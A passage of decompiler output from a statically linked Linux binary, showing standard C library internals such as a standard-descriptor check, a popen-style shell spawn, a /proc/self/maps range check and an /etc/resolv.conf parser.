  while (puVar13 != auStack_58 + -(lVar5 + 0x18U & 0xfffffffffffff000)) {
    puVar12 = puVar3 + -0x1000;
    *(undefined8 *)(puVar3 + -8) = *(undefined8 *)(puVar3 + -8);
    puVar13 = puVar3 + -0x1000;
    puVar3 = puVar3 + -0x1000;
  }
  uVar8 = (ulong)((uint)(lVar5 + 0x18U) & 0xff0);
  lVar2 = -uVar8;
  if (uVar8 != 0) {
    *(undefined8 *)(puVar12 + -8) = *(undefined8 *)(puVar12 + -8);
  }
  *(undefined8 *)(puVar12 + lVar2 + -8) = 0x46e419;
  uVar6 = thunk_FUN_0043e600((ulong)(puVar12 + lVar2 + 0xf) & 0xfffffffffffffff0,lVar15,lVar5 + 1);
  *(undefined8 *)(puVar12 + lVar2 + -8) = 0x46e421;
  uVar6 = FUN_0043ec10(uVar6);
  return uVar6;
}

// ---- FUN_00470740 @ 00470740 ----

void FUN_00470740(void)

{
  int iVar1;
  long in_FS_OFFSET;
  undefined1 local_98 [24];
  uint local_80;
  long local_70;
  
  iVar1 = FUN_0045a220(0,1);
  if (((iVar1 == -1) && (*(int *)(in_FS_OFFSET + -0x18) == 9)) &&
     ((iVar1 = FUN_0045a3e0("/dev/full",0x20001,0), iVar1 != 0 ||
      (((iVar1 = FUN_00459ea0(0,local_98), iVar1 != 0 || ((local_80 & 0xf000) != 0x2000)) ||
       (local_70 != 0x107)))))) {
    do {
    } while( true );
  }
  iVar1 = FUN_0045a220(1,1);
  if (((iVar1 == -1) && (*(int *)(in_FS_OFFSET + -0x18) == 9)) &&
     (((iVar1 = FUN_0045a3e0("/dev/null",0x20000,0), iVar1 != 1 ||
       ((iVar1 = FUN_00459ea0(1,local_98), iVar1 != 0 || ((local_80 & 0xf000) != 0x2000)))) ||
      (local_70 != 0x103)))) {
    do {
    } while( true );
  }
  iVar1 = FUN_0045a220(2,1);
  if ((iVar1 != -1) || (*(int *)(in_FS_OFFSET + -0x18) != 9)) {
    return;
  }
  iVar1 = FUN_0045a3e0("/dev/null",0x20000,0);
  if ((((iVar1 == 2) && (iVar1 = FUN_00459ea0(2,local_98), iVar1 == 0)) &&
      ((local_80 & 0xf000) == 0x2000)) && (local_70 == 0x103)) {
    return;
  }
  do {
  } while( true );
}

// ---- FUN_0049ac20 @ 0049ac20 ----

void FUN_0049ac20(void)

{
  int iVar1;
  
  iVar1 = DAT_00563f10;
  if (DAT_005503e0 == '\0') {
    if (DAT_00563f14 == 0) {
      DAT_00563f18 = 0;
      LOCK();
      DAT_00563f10 = DAT_00563f14;
      UNLOCK();
      if (iVar1 < 2) {
        DAT_00563f18 = 0;
        return;
      }
      FUN_00433b40(&DAT_00563f10);
      return;
    }
  }
  else if (DAT_00563f14 == 0) {
    DAT_00563f18 = 0;
    DAT_00563f10 = 0;
    return;
  }
  DAT_00563f14 = DAT_00563f14 + -1;
  return;
}

// ---- FUN_0049adb0 @ 0049adb0 ----

uint * FUN_0049adb0(uint *param_1,undefined8 param_2,char *param_3)

{
  char cVar1;
  long lVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  uint uVar7;
  uint *puVar8;
  long in_FS_OFFSET;
  bool bVar9;
  long local_128;
  uint local_110;
  uint local_10c;
  code *local_f8;
  undefined8 local_f0;
  uint local_d0 [2];
  undefined *local_c8;
  undefined *puStack_c0;
  undefined *local_b8;
  undefined8 uStack_b0;
  undefined8 local_a8;
  undefined1 local_98 [88];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  cVar1 = *param_3;
  if (cVar1 == '\0') {
LAB_0049adff:
    *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x16;
  }
  else {
    bVar3 = false;
    uVar6 = 0;
    uVar7 = 0;
    do {
      if (cVar1 == 'r') {
        uVar7 = 1;
      }
      else if (cVar1 == 'w') {
        uVar6 = 1;
      }
      else {
        if (cVar1 != 'e') goto LAB_0049adff;
        bVar3 = true;
      }
      cVar1 = param_3[1];
      param_3 = param_3 + 1;
    } while (cVar1 != '\0');
    if (uVar7 == uVar6) goto LAB_0049adff;
    if (param_1[0x1c] == 0xffffffff) {
      iVar5 = FUN_004a8c40(local_d0,0x80000);
      if (-1 < iVar5) {
        if (uVar7 != 0) {
          local_128 = 0;
          local_10c = 8;
        }
        else {
          local_128 = 4;
          local_10c = 4;
        }
        local_110 = (uint)(uVar7 == 0);
        FUN_004a8220(local_98);
        uVar6 = local_d0[(int)uVar7];
        if (uVar6 == uVar7) {
          uVar6 = FUN_00459e10(uVar7,0x406,0);
          if (-1 < (int)uVar6) {
            FUN_0045a1e0(local_d0[(int)uVar7]);
            local_d0[(int)uVar7] = uVar6;
            goto LAB_0049aef3;
          }
        }
        else {
LAB_0049aef3:
          iVar5 = FUN_004a80b0(local_98,uVar6,uVar7);
          if (iVar5 == 0) {
            local_f0 = 0;
            local_f8 = FUN_0049ac20;
            FUN_004339a0(&local_f8);
            lVar2 = *(long *)(in_FS_OFFSET + 0x10);
            puVar8 = DAT_00563f20;
            if ((DAT_005503e0 == '\0') || (DAT_00563f18 != 0)) {
              if (lVar2 == DAT_00563f18) {
                DAT_00563f14 = DAT_00563f14 + 1;
                lVar2 = DAT_00563f18;
              }
              else {
                LOCK();
                bVar9 = DAT_00563f10 == 0;
                if (bVar9) {
                  DAT_00563f10 = 1;
                }
                UNLOCK();
                if (!bVar9) {
                  FUN_00433a80(&DAT_00563f10);
                  puVar8 = DAT_00563f20;
                }
              }
            }
            else {
              DAT_00563f10 = 1;
            }
            for (; DAT_00563f18 = lVar2, puVar8 != (uint *)0x0; puVar8 = *(uint **)(puVar8 + 0x3a))
            {
              if ((uVar7 != puVar8[0x1c]) && (iVar5 = FUN_004a8040(local_98), iVar5 != 0))
              goto LAB_0049b0fd;
              lVar2 = DAT_00563f18;
            }
            puStack_c0 = &DAT_00516878;
            local_a8 = 0;
            local_b8 = &DAT_0051687b;
            local_c8 = PTR_s_sh_0054b420;
            uStack_b0 = param_2;
            iVar5 = FUN_00458920(param_1 + 0x38,"/bin/sh",local_98,0,&local_c8,DAT_005636c8);
            if (iVar5 == 0) {
              FUN_0045a1e0(local_d0[(int)uVar7]);
              puVar8 = (uint *)((long)local_d0 + local_128);
              if (!bVar3) {
                FUN_00459e10(*puVar8,2,0);
              }
              param_1[0x1c] = *puVar8;
              puVar8 = param_1;
              *(uint **)(param_1 + 0x3a) = DAT_00563f20;
              DAT_00563f20 = puVar8;
            }
LAB_0049b0fd:
            iVar4 = DAT_00563f10;
            if (DAT_005503e0 == '\0') {
              if (DAT_00563f14 != 0) goto LAB_0049b210;
              DAT_00563f18 = 0;
              LOCK();
              DAT_00563f10 = DAT_00563f14;
              UNLOCK();
              if (1 < iVar4) {
                FUN_00433b40(&DAT_00563f10);
              }
            }
            else if (DAT_00563f14 == 0) {
              DAT_00563f18 = 0;
              DAT_00563f10 = 0;
            }
            else {
LAB_0049b210:
              DAT_00563f14 = DAT_00563f14 + -1;
            }
            FUN_004339f0(&local_f8);
            FUN_004a8150(local_98);
            if (iVar5 == 0) {
              *param_1 = *param_1 & 0xfffffff3 | local_10c;
              goto LAB_0049ae0f;
            }
            *(int *)(in_FS_OFFSET + -0x18) = iVar5;
          }
        }
        FUN_0045a1e0(local_d0[(int)uVar7]);
        FUN_0045a1e0(local_d0[(int)local_110]);
      }
    }
  }
  param_1 = (uint *)0x0;
LAB_0049ae0f:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return param_1;
}

// ---- FUN_0049c200 @ 0049c200 ----

ulong FUN_0049c200(uint *param_1)

{
  long *plVar1;
  uint *puVar2;
  int iVar3;
  ulong uVar4;
  uint *puVar5;
  uint *puVar6;
  long lVar7;
  
  if ((int)param_1[0x30] < 0) {
    return 0xffffffff;
  }
  if (param_1[0x30] == 0) {
    iVar3 = FUN_0049e800(param_1,1);
    if (iVar3 != 1) {
      return 0xffffffff;
    }
    if (param_1[0x30] == 0) {
      FUN_0049e800(param_1,1);
    }
  }
  if (((*param_1 & 0x800) != 0) && (iVar3 = FUN_0049c170(param_1), iVar3 == -1)) {
    return 0xffffffff;
  }
  plVar1 = *(long **)(param_1 + 0x28);
  puVar5 = (uint *)*plVar1;
  puVar6 = (uint *)plVar1[1];
  if (puVar5 < puVar6) {
LAB_0049c2f0:
    *plVar1 = (long)(puVar5 + 1);
    return (ulong)*puVar5;
  }
  if ((*param_1 & 0x100) == 0) {
    if (*(long *)(param_1 + 0x18) != 0) {
LAB_0049c337:
      iVar3 = FUN_0049b680(param_1,puVar6);
      if (iVar3 != 0) {
        return 0xffffffff;
      }
      goto LAB_0049c2a0;
    }
    if (plVar1[9] == 0) goto LAB_0049c2a0;
    lVar7 = plVar1[8];
  }
  else {
    puVar2 = (uint *)plVar1[10];
    lVar7 = plVar1[2];
    *param_1 = *param_1 & 0xfffffeff;
    puVar5 = (uint *)plVar1[8];
    plVar1[10] = (long)puVar6;
    plVar1[8] = lVar7;
    plVar1[1] = (long)puVar2;
    plVar1[2] = (long)puVar5;
    if (puVar5 < puVar2) goto LAB_0049c2f0;
    *plVar1 = (long)puVar5;
    puVar6 = puVar2;
    if (*(long *)(param_1 + 0x18) != 0) goto LAB_0049c337;
    if (plVar1[9] == 0) goto LAB_0049c2a0;
  }
  FUN_0043c9f0(lVar7);
  lVar7 = *(long *)(param_1 + 0x28);
  *(undefined8 *)(lVar7 + 0x50) = 0;
  *(undefined1 (*) [16])(lVar7 + 0x40) = (undefined1  [16])0x0;
LAB_0049c2a0:
  lVar7 = *(long *)(param_1 + 0x36);
  if (0x92f < lVar7 - 0x54cba0U) {
    FUN_0042cbe0();
  }
  uVar4 = (**(code **)(lVar7 + 0x28))(param_1);
  return uVar4;
}

// ---- FUN_0049ec20 @ 0049ec20 ----

int FUN_0049ec20(long param_1)

{
  long in_FS_OFFSET;
  
  if (((*(byte *)(param_1 + 1) & 0x20) != 0) && (-1 < *(int *)(param_1 + 0x70))) {
    return *(int *)(param_1 + 0x70);
  }
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 9;
  return -1;
}

// ---- FUN_004aa330 @ 004aa330 ----

ulong FUN_004aa330(ulong param_1,long param_2)

{
  char *pcVar1;
  char *pcVar2;
  char cVar3;
  uint uVar4;
  ulong uVar5;
  uint *puVar6;
  long lVar7;
  ulong uVar8;
  ulong uVar9;
  long in_FS_OFFSET;
  char *local_60;
  undefined8 local_58;
  char *local_50;
  char *local_48;
  long local_40;
  
  uVar5 = FUN_004b3d00();
  if (((int)uVar5 == 0) || ((int)uVar5 == 1)) {
    return uVar5;
  }
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  puVar6 = (uint *)FUN_0042bf70("/proc/self/maps",&DAT_00516efc);
  if (puVar6 == (uint *)0x0) {
    uVar5 = (ulong)(3 - (*(int *)(in_FS_OFFSET + -0x18) == 2 ||
                        *(int *)(in_FS_OFFSET + -0x18) == 0xd));
  }
  else {
    uVar4 = *puVar6;
    *puVar6 = uVar4 | 0x8000;
    local_60 = (char *)0x0;
    local_58 = 0;
    pcVar2 = local_48;
    if ((uVar4 & 0x10) == 0) {
      uVar5 = param_1 + param_2;
      do {
        lVar7 = FUN_0049a8b0(&local_60,&local_58,10,puVar6);
        pcVar2 = local_48;
        if ((((lVar7 < 1) ||
             (uVar8 = FUN_0048eb30(local_60,&local_50,0x10), pcVar2 = local_48, local_50 == local_60
             )) || (pcVar1 = local_50 + 1, cVar3 = *local_50, local_50 = pcVar1, cVar3 != '-')) ||
           ((uVar9 = FUN_0048eb30(pcVar1,&local_48,0x10), pcVar2 = local_48, local_48 == local_50 ||
            (pcVar2 = local_48 + 1, *local_48 != ' ')))) break;
        if ((uVar8 < uVar5) && (param_1 < uVar9)) {
          pcVar2 = local_48 + 2;
          if ((local_48[1] == 'r') && (pcVar2 = local_48 + 3, local_48[2] == '-')) {
            if (param_1 < uVar8) {
LAB_004aa4dd:
              lVar7 = uVar8 + param_2;
              param_2 = (param_2 - uVar5) + uVar8;
              if (uVar9 < uVar5) {
                param_2 = lVar7 - uVar9;
              }
LAB_004aa418:
              if (param_2 != 0) goto LAB_004aa421;
            }
            else if (uVar9 < uVar5) {
              if (param_1 < uVar8) goto LAB_004aa4dd;
              param_2 = (param_2 + param_1) - uVar9;
              goto LAB_004aa418;
            }
            uVar5 = 0;
            local_48 = pcVar2;
            goto LAB_004aa509;
          }
          break;
        }
LAB_004aa421:
        local_48 = pcVar2;
        pcVar2 = local_48;
      } while ((*puVar6 & 0x10) == 0);
    }
    local_48 = pcVar2;
    uVar5 = (ulong)(param_2 != 0);
LAB_004aa509:
    FUN_0042b970(puVar6);
    FUN_0043c9f0(local_60);
  }
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return uVar5;
}

// ---- FUN_004ad560 @ 004ad560 ----
undefined8 FUN_004ad560(undefined8 *param_1,long param_2)

{
  char *pcVar1;
  uint *puVar2;
  undefined8 uVar3;
  bool bVar4;
  bool bVar5;
  char cVar6;
  int iVar7;
  undefined4 uVar8;
  uint *puVar9;
  long lVar10;
  char *pcVar11;
  undefined1 *puVar12;
  undefined8 *puVar13;
  undefined8 *puVar14;
  ulong uVar15;
  undefined8 uVar16;
  undefined4 *puVar17;
  bool bVar18;
  uint uVar19;
  bool bVar20;
  byte *pbVar21;
  uint uVar22;
  byte bVar23;
  long in_FS_OFFSET;
  byte *local_270;
  uint local_254;
  undefined8 local_250;
  undefined8 local_248;
  undefined8 uStack_240;
  char *local_238;
  long local_230;
  long lStack_228;
  undefined8 *local_220;
  undefined8 local_218 [3];
  char *local_200;
  long local_1f8;
  long lStack_1f0;
  undefined8 *local_1e8;
  undefined8 local_1e0 [6];
  undefined1 local_1b0 [16];
  long local_1a0;
  undefined1 local_198 [8];
  undefined8 *local_190;
  long local_188;
  undefined8 *local_180;
  long local_178;
  long local_170;
  undefined8 local_168;
  uint local_160;
  undefined8 local_15c;
  undefined4 local_154;
  undefined1 local_148 [255];
  undefined1 local_49;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_004ac8c0();
  puVar9 = (uint *)FUN_0042bf70("/etc/resolv.conf",&DAT_00516efc);
  if ((puVar9 == (uint *)0x0) &&
     ((0x28 < *(uint *)(in_FS_OFFSET + -0x18) ||
      ((0x10000302006U >> ((ulong)*(uint *)(in_FS_OFFSET + -0x18) & 0x3f) & 1) == 0)))) {
    uVar16 = 0;
    goto LAB_004ad978;
  }
  local_238 = (char *)0x0;
  local_200 = (char *)0x0;
  local_1a0 = 0;
  local_230 = _DAT_005195e0;
  lStack_228 = _UNK_005195e8;
  local_1f8 = _DAT_005195f0;
  lStack_1f0 = _UNK_005195f8;
  local_1b0 = (undefined1  [16])0x0;
  if (param_1 == (undefined8 *)0x0) {
    local_15c = DAT_00519330;
    local_160 = 0x2c1;
  }
  else {
    local_15c = *param_1;
    local_160 = (uint)param_1[1] | 1;
  }
  local_154 = 1;
  local_250 = 0;
  local_220 = local_218;
  local_1e8 = local_1e0;
  lVar10 = FUN_00420c60("LOCALDOMAIN");
  if (lVar10 == 0) {
    bVar20 = false;
LAB_004ad6f6:
    if (puVar9 != (uint *)0x0) {
      *puVar9 = *puVar9 | 0x8000;
LAB_004ad710:
      lVar10 = FUN_00494320(&local_238,&local_250,puVar9);
      pcVar11 = local_238;
      if (0 < lVar10) {
        if ((*local_238 != ';') && (*local_238 != '#')) {
          iVar7 = thunk_FUN_0043ecd0(local_238,"domain",6);
          if (iVar7 == 0) {
            if ((pcVar11[6] == ' ') || (pcVar11[6] == '\t')) {
              if (!bVar20) {
                pcVar11 = pcVar11 + 6;
                do {
                  do {
                    cVar6 = pcVar11[1];
                    pcVar11 = pcVar11 + 1;
                  } while (cVar6 == ' ');
                } while (cVar6 == '\t');
                if ((cVar6 != '\0') && (cVar6 != '\n')) {
                  pcVar11 = (char *)FUN_0043ec10();
                  if (pcVar11 == (char *)0x0) goto LAB_004ad88b;
                  FUN_0043c9f0(local_200);
                  local_1f8 = 0;
                  local_200 = pcVar11;
                  if (lStack_1f0 != -1) {
                    if (lStack_1f0 == 0) {
                      cVar6 = FUN_004a02a0(&local_1f8,local_1e0,8);
                      if (cVar6 == '\0') {
                        if (local_1e8 != local_1e0) {
                          FUN_0043c9f0();
                        }
                        lStack_1f0 = _UNK_00519488;
                        local_1f8 = _DAT_00519480;
                        local_1e8 = local_1e0;
                      }
                      else {
                        local_1e8[local_1f8] = pcVar11;
                        local_1f8 = local_1f8 + 1;
                      }
                    }
                    else {
                      local_1f8 = 1;
                      *local_1e8 = pcVar11;
                    }
                  }
                  puVar12 = (undefined1 *)thunk_FUN_004c1b50(pcVar11,&DAT_00517bfa);
                  if (puVar12 != (undefined1 *)0x0) {
                    *puVar12 = 0;
                  }
                }
              }
              goto LAB_004ad710;
            }
          }
          else {
            iVar7 = thunk_FUN_0043ecd0(pcVar11,"search",6);
            if ((iVar7 == 0) &&
               (cVar6 = pcVar11[6], bVar18 = cVar6 == ' ' || cVar6 == '\t',
               cVar6 == ' ' || cVar6 == '\t')) {
              if (!bVar20) {
                pcVar11 = pcVar11 + 6;
                do {
                  do {
                    cVar6 = pcVar11[1];
                    pcVar11 = pcVar11 + 1;
                  } while (cVar6 == ' ');
                } while (cVar6 == '\t');
                if (cVar6 != '\0' && cVar6 != '\n') {
                  puVar12 = (undefined1 *)thunk_FUN_0043ea70(pcVar11,10);
                  if (puVar12 != (undefined1 *)0x0) {
                    *puVar12 = 0;
                  }
                  pcVar11 = (char *)FUN_0043ec10(pcVar11);
                  if (pcVar11 == (char *)0x0) goto LAB_004ad88b;
                  FUN_0043c9f0(local_200);
                  local_1f8 = 0;
                  local_200 = pcVar11;
                  if (lStack_1f0 != -1) {
                    if (lStack_1f0 == 0) {
                      cVar6 = FUN_004a02a0(&local_1f8,local_1e0,8);
                      if (cVar6 == '\0') {
                        if (local_1e8 != local_1e0) {
                          FUN_0043c9f0();
                        }
                        lStack_1f0 = _UNK_00519488;
                        local_1f8 = _DAT_00519480;
                        local_1e8 = local_1e0;
                      }
                      else {
                        local_1e8[local_1f8] = pcVar11;
                        local_1f8 = local_1f8 + 1;
                      }
                    }
                    else {
                      local_1f8 = 1;
                      *local_1e8 = pcVar11;
                    }
                  }
                  cVar6 = *pcVar11;
                  if (cVar6 != '\0') {
                    bVar4 = bVar18;
                    if (cVar6 == ' ') goto LAB_004adacf;
                    do {
                      if (cVar6 == '\t') goto LAB_004adacf;
                      bVar5 = bVar18;
                      if ((!bVar4) && (lStack_1f0 != -1)) {
                        if (lStack_1f0 == local_1f8) {
                          cVar6 = FUN_004a02a0(&local_1f8,local_1e0,8);
                          if (cVar6 == '\0') {
                            if (local_1e8 != local_1e0) {
                              FUN_0043c9f0();
                            }
                            lStack_1f0 = _UNK_00519488;
                            local_1f8 = _DAT_00519480;
                            local_1e8 = local_1e0;
                          }
                          else {
                            local_1e8[local_1f8] = pcVar11;
                            local_1f8 = local_1f8 + 1;
                          }
                        }
                        else {
                          local_1e8[local_1f8] = pcVar11;
                          local_1f8 = local_1f8 + 1;
                        }
                      }
                      while( true ) {
                        cVar6 = pcVar11[1];
                        pcVar11 = pcVar11 + 1;
                        if (cVar6 == '\0') goto LAB_004ad710;
                        bVar4 = bVar5;
                        if (cVar6 != ' ') break;
LAB_004adacf:
                        *pcVar11 = '\0';
                        bVar5 = false;
                      }
                    } while( true );
                  }
                }
              }
              goto LAB_004ad710;
            }
          }
          iVar7 = thunk_FUN_0043ecd0(pcVar11,"nameserver",10);
          if ((iVar7 != 0) || ((pcVar11[10] != ' ' && (pcVar11[10] != '\t')))) {
            iVar7 = thunk_FUN_0043ecd0(pcVar11,"sortlist",8);
            if ((iVar7 == 0) && ((bVar23 = pcVar11[8], bVar23 == 0x20 || (bVar23 == 9)))) {
              local_270 = (byte *)(pcVar11 + 8);
LAB_004adcfd:
              pbVar21 = local_270;
              if (0x3b < bVar23) goto LAB_004add3d;
LAB_004add03:
              uVar15 = 1L << (bVar23 & 0x3f);
              if ((uVar15 & 0x800000000000401) == 0) {
                pbVar21 = local_270;
                if ((uVar15 & 0x100000200) != 0) goto code_r0x004add2e;
                goto LAB_004add3d;
              }
              goto LAB_004ad710;
            }
            iVar7 = thunk_FUN_0043ecd0(pcVar11,"options",7);
            if ((iVar7 == 0) && ((pcVar11[7] == ' ' || (pcVar11[7] == '\t')))) {
              FUN_004ad080(&local_238,pcVar11 + 7);
            }
            goto LAB_004ad710;
          }
          pcVar11 = pcVar11 + 10;
          do {
            do {
              pcVar1 = pcVar11 + 1;
              pcVar11 = pcVar11 + 1;
            } while (*pcVar1 == ' ');
          } while (*pcVar1 == '\t');
          puVar12 = (undefined1 *)thunk_FUN_004c1b50(pcVar11,&DAT_00517bfa);
          if (puVar12 != (undefined1 *)0x0) {
            *puVar12 = 0;
          }
          if (((*pcVar11 == '\0') || (*pcVar11 == '\n')) ||
             (iVar7 = FUN_0045c4a0(pcVar11,&local_254), uVar19 = local_254, iVar7 == 0)) {
            puVar12 = (undefined1 *)thunk_FUN_0043ea70(pcVar11,0x25);
            if (puVar12 != (undefined1 *)0x0) {
              *puVar12 = 0;
            }
            if (*pcVar11 == '\0') goto LAB_004ad710;
            iVar7 = FUN_004ab9f0(10,pcVar11,&local_248);
            if (iVar7 < 1) goto LAB_004ad710;
            puVar13 = (undefined8 *)FUN_0043c4b0(0x1c);
            if (puVar13 == (undefined8 *)0x0) goto LAB_004ad88b;
            *puVar13 = 0x3500000a;
            *(undefined4 *)(puVar13 + 3) = 0;
            puVar13[1] = local_248;
            puVar13[2] = uStack_240;
            if (puVar12 != (undefined1 *)0x0) {
              FUN_004aa990(&local_248,puVar12 + 1,puVar13 + 3);
            }
          }
          else {
            puVar13 = (undefined8 *)FUN_0043c4b0(0x10);
            if (puVar13 == (undefined8 *)0x0) goto LAB_004ad88b;
            *(undefined4 *)puVar13 = 0x35000002;
            *(uint *)((long)puVar13 + 4) = uVar19;
          }
          puVar14 = (undefined8 *)FUN_004ad420(&local_230);
          if (puVar14 == (undefined8 *)0x0) {
            FUN_0043c9f0(puVar13);
            goto LAB_004ad88b;
          }
          *puVar14 = puVar13;
        }
        goto LAB_004ad710;
      }
      if ((*puVar9 & 0x20) != 0) goto LAB_004ad88b;
    }
    if (local_230 == 0) {
      puVar13 = (undefined8 *)FUN_004ad420(&local_230);
      if (puVar13 != (undefined8 *)0x0) {
        uVar8 = FUN_004c6760(0x7f,1);
        puVar17 = (undefined4 *)FUN_0043c4b0(0x10);
        if (puVar17 != (undefined4 *)0x0) {
          puVar17[1] = uVar8;
          *puVar17 = 0x35000002;
          *puVar13 = puVar17;
          goto LAB_004addd7;
        }
        *puVar13 = 0;
      }
      goto LAB_004ad88b;
    }
LAB_004addd7:
    if (local_1f8 == 0) {
      local_49 = 0;
      iVar7 = FUN_004c4a10(local_148,0xff);
      if ((iVar7 == 0) && (lVar10 = thunk_FUN_0043ea70(local_148,0x2e), lVar10 != 0)) {
        pcVar11 = (char *)FUN_0043ec10(lVar10 + 1);
        if (pcVar11 == (char *)0x0) goto LAB_004ad88b;
        FUN_0043c9f0(local_200);
        local_200 = pcVar11;
        if (lStack_1f0 != -1) {
          if (lStack_1f0 == local_1f8) {
            cVar6 = FUN_004a02a0(&local_1f8,local_1e0,8);
            if (cVar6 == '\0') {
              if (local_1e8 != local_1e0) {
                FUN_0043c9f0();
              }
              lStack_1f0 = _UNK_00519488;
              local_1f8 = _DAT_00519480;
              local_1e8 = local_1e0;
            }
            else {
              local_1e8[local_1f8] = pcVar11;
              local_1f8 = local_1f8 + 1;
            }
          }
          else {
            local_1e8[local_1f8] = pcVar11;
            local_1f8 = local_1f8 + 1;
          }
        }
      }
    }
    lVar10 = FUN_00420c60("RES_OPTIONS");
    if (lVar10 != 0) {
      FUN_004ad080(&local_238,lVar10);
    }
    if (((lStack_228 == -1) || (lStack_1f0 == -1)) || (local_1b0._8_8_ == -1)) {
      *(undefined4 *)(in_FS_OFFSET + -0x18) = 0xc;
      goto LAB_004ad88b;
    }
    if ((param_2 != 0) && (cVar6 = FUN_004c48d0(param_2,puVar9), cVar6 == '\0')) goto LAB_004ad88b;
    local_190 = local_220;
    local_188 = local_230;
    local_180 = local_1e8;
    local_178 = local_1f8;
    local_170 = local_1a0;
    local_168 = local_1b0._0_8_;
    uVar16 = FUN_004af1f0(local_198);
  }
  else {
    pcVar11 = (char *)FUN_0043ec10(lVar10);
    if (pcVar11 != (char *)0x0) {
      FUN_0043c9f0(local_200);
      local_200 = pcVar11;
      if (lStack_1f0 != -1) {
        if (lStack_1f0 == local_1f8) {
          cVar6 = FUN_004a02a0(&local_1f8,local_1e0,8);
          if (cVar6 == '\0') {
            if (local_1e8 != local_1e0) {
              FUN_0043c9f0();
            }
            lStack_1f0 = _UNK_00519488;
            local_1f8 = _DAT_00519480;
            local_1e8 = local_1e0;
          }
          else {
            local_1e8[local_1f8] = pcVar11;
            local_1f8 = local_1f8 + 1;
          }
        }
        else {
          local_1e8[local_1f8] = pcVar11;
          local_1f8 = local_1f8 + 1;
        }
      }
      bVar20 = true;
      cVar6 = *pcVar11;
      while (cVar6 != '\0') {
        if (cVar6 == '\n') {
          *pcVar11 = '\0';
          break;
        }
        if ((cVar6 == ' ') || (cVar6 == '\t')) {
          *pcVar11 = '\0';
          bVar20 = false;
        }
        else {
          if ((!bVar20) && (lStack_1f0 != -1)) {
            if (lStack_1f0 == local_1f8) {
              cVar6 = FUN_004a02a0(&local_1f8,local_1e0,8);
              if (cVar6 == '\0') {
                if (local_1e8 != local_1e0) {
                  FUN_0043c9f0();
                }
                lStack_1f0 = _UNK_00519488;
                local_1f8 = _DAT_00519480;
                local_1e8 = local_1e0;
              }
              else {
                local_1e8[local_1f8] = pcVar11;
                local_1f8 = local_1f8 + 1;
              }
            }
            else {
              local_1e8[local_1f8] = pcVar11;
              local_1f8 = local_1f8 + 1;
            }
          }
          bVar20 = true;
        }
        pcVar1 = pcVar11 + 1;
        pcVar11 = pcVar11 + 1;
        cVar6 = *pcVar1;
      }
      bVar20 = true;
      goto LAB_004ad6f6;
    }
LAB_004ad88b:
    uVar16 = 0;
  }
  FUN_0043c9f0(local_238);
  FUN_0043c9f0(local_200);
  if (local_230 != 0) {
    puVar13 = local_220 + local_230;
    puVar14 = local_220;
    do {
      uVar3 = *puVar14;
      puVar14 = puVar14 + 1;
      FUN_0043c9f0(uVar3);
    } while (puVar13 != puVar14);
  }
  if (local_220 != local_218) {
    FUN_0043c9f0(local_220);
  }
  local_230 = _DAT_005195e0;
  lStack_228 = _UNK_005195e8;
  local_220 = local_218;
  if (local_1e8 != local_1e0) {
    FUN_0043c9f0();
  }
  local_1f8 = _DAT_005195f0;
  lStack_1f0 = _UNK_005195f8;
  local_1e8 = local_1e0;
  FUN_0043c9f0(local_1a0);
  local_1a0 = 0;
  local_1b0 = (undefined1  [16])0x0;
  if (puVar9 != (uint *)0x0) {
    uVar8 = *(undefined4 *)(in_FS_OFFSET + -0x18);
    FUN_0042b970(puVar9);
    *(undefined4 *)(in_FS_OFFSET + -0x18) = uVar8;
  }
LAB_004ad978:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar16;
  }
  FUN_0045c240();
code_r0x004add2e:
  bVar23 = local_270[1];
  local_270 = local_270 + 1;
  pbVar21 = local_270;
  if (bVar23 < 0x3c) goto LAB_004add03;
LAB_004add3d:
  local_270 = pbVar21;
LAB_004add4b:
  if (bVar23 != 0x2f) {
    if (bVar23 == 0x3b) {
      *local_270 = 0;
      iVar7 = FUN_0045c4a0(pbVar21,&local_254);
      uVar19 = local_254;
      if (iVar7 != 0) goto LAB_004adfc7;
      *local_270 = 0x3b;
      goto LAB_004ad710;
    }
    if (bVar23 != 0x26) {
      if ((-1 < (char)bVar23) &&
         ((*(byte *)(*(long *)(in_FS_OFFSET + -0x40) + 1 + (long)(char)bVar23 * 2) & 0x20) == 0))
      goto code_r0x004add79;
      goto LAB_004add87;
    }
  }
  *local_270 = 0;
  iVar7 = FUN_0045c4a0(pbVar21,&local_254);
  uVar19 = local_254;
  if (iVar7 == 0) {
    *local_270 = bVar23;
    goto LAB_004add03;
  }
  *local_270 = bVar23;
  pbVar21 = local_270 + 1;
  bVar23 = local_270[1];
  local_270 = pbVar21;
  if ((bVar23 != 0x3b) && ('\0' < (char)bVar23)) {
    while ((*(byte *)(*(long *)(in_FS_OFFSET + -0x40) + 1 + (long)(char)bVar23 * 2) & 0x20) == 0) {
      bVar23 = local_270[1];
      local_270 = local_270 + 1;
      if ((bVar23 == 0x3b) || ((char)bVar23 < '\x01')) break;
    }
  }
  *local_270 = 0;
  iVar7 = FUN_0045c4a0(pbVar21,&local_254);
  uVar22 = local_254;
  if (iVar7 == 0) {
LAB_004adfc7:
    uVar22 = 0xff;
    if ((int)(uVar19 >> 0x18 | (uVar19 & 0xff0000) >> 8 | (uVar19 & 0xff00) << 8 | uVar19 << 0x18) <
        0) {
      uVar22 = 0xffff;
      if ((uVar19 << 0x18 & 0xc0000000) != 0x80000000) {
        uVar22 = 0xffffff;
      }
    }
  }
  if (local_1b0._8_8_ != -1) {
    uVar16 = local_1b0._0_8_;
    if (local_1b0._8_8_ == local_1b0._0_8_) {
      cVar6 = FUN_004a02a0(local_1b0,0,8);
      if (cVar6 == '\0') {
        FUN_0043c9f0();
        local_1a0 = 0;
        local_1b0._8_8_ = _UNK_00519488;
        local_1b0._0_8_ = _DAT_00519480;
      }
      else {
        uVar16 = local_1b0._0_8_;
        local_1b0._0_8_ = local_1b0._0_8_ + 1;
        *(uint *)(local_1a0 + uVar16 * 8) = uVar19;
